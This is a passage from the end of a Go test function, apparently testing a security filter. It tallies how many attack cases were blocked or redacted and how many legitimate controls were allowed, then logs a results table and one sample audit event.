			attacksTotal++
			if r.passed {
				attacksPassed++
			}
		} else {
			legitTotal++
			if r.passed {
				legitPassed++
			}
		}
		fmt.Fprintf(&table, "%-3s | %-11s | %-6s | %-8s | %-8s | %s (pass=%v)\n",
			r.id, r.layer, r.kind, r.expected, r.actual, r.control, r.passed)
	}
	fmt.Fprintf(&table, "\nSummary: %d/%d attacks blocked/redacted, %d/%d legitimate controls allowed (%d false positives).",
		attacksPassed, attacksTotal, legitPassed, legitTotal, legitTotal-legitPassed)
	t.Log(table.String())

	for _, ev := range audit.snapshot() {
		if ev.CallID == "A1-sql-1" {
			pretty, _ := json.MarshalIndent(ev, "", "  ")
			t.Logf("\nSample AuditEvent (A1-sql-1):\n%s", string(pretty))
			break
		}
	}
}

func boolAct(ok bool, good, bad string) string {
	if ok {
		return good
	}
	return bad
}
